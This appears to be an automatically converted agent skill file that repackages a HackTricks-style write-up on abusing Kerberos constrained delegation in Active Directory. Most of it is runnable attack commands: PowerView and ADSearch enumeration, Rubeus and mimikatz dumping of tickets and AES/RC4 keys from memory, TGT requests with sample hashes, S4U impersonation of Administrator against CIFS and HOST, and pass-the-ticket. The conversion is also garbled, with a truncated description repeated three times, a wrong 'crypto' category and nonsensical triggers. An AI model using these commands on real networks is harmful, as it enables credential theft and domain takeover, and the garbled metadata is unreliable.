---
id: challenge-constrained-delegation-147042
name: Constrained Delegation
description: Using this a Domain admin can allow a computer to impersonate a user or computer against a service of a machine. Service for User to self (_S4U2self_): If a service account has a _userAccountControl_ value containing TRUSTED\_TO\_AUTH\_FOR\_DELEGATION.aspx) (T2A4D), then it can obtain a TGS for itself (the service) on behalf of any other user. Service for User to Proxy(_S4U2proxy_): A service account could obtain a TGS on behalf any user to the service set in msDS-AllowedToDelegateTo. To do so, it first need a TGS from that user to itself, but it can use S4U2self to obtain that TGS before requ
category: crypto
triggers: [constrained delegation, aes, unknown, constrained, delegation]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-8e85b94587c2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Constrained Delegation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-8e85b94587c2.json` (`TECH-73A50C7E7625D132`)
**Source validation:** `imported`

## When to use

- Constrained Delegation
- aes
- Unknown

## Steps

### 1. Constrained Delegation

Using this a Domain admin can allow a computer to impersonate a user or computer against a service of a machine. Service for User to self (_S4U2self_): If a service account has a _userAccountControl_ value containing TRUSTED\_TO\_AUTH\_FOR\_DELEGATION.aspx) (T2A4D), then it can obtain a TGS for itself (the service) on behalf of any other user. Service for User to Proxy(_S4U2proxy_): A service account could obtain a TGS on behalf any user to the service set in msDS-AllowedToDelegateTo. To do so,

```bash
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

### 2. Constrained Delegation (command 2)

Using this a Domain admin can allow a computer to impersonate a user or computer against a service of a machine. Service for User to self (_S4U2self_): If a service account has a _userAccountControl_ value containing TRUSTED\_TO\_AUTH\_FOR\_DELEGATION.aspx) (T2A4D), then it can obtain a TGS for itself (the service) on behalf of any other user. Service for User to Proxy(_S4U2proxy_): A service account could obtain a TGS on behalf any user to the service set in msDS-AllowedToDelegateTo. To do so,

```bash
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

### 3. Constrained Delegation (command 3)

Using this a Domain admin can allow a computer to impersonate a user or computer against a service of a machine. Service for User to self (_S4U2self_): If a service account has a _userAccountControl_ value containing TRUSTED\_TO\_AUTH\_FOR\_DELEGATION.aspx) (T2A4D), then it can obtain a TGS for itself (the service) on behalf of any other user. Service for User to Proxy(_S4U2proxy_): A service account could obtain a TGS on behalf any user to the service set in msDS-AllowedToDelegateTo. To do so,

```bash
#Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

#Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

## Placeholders to review

`SYSTEM`, `RC4`, `CIFS`, `DOLLARCORP`, `MONEYCORP`, `HOST`, `S4U`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
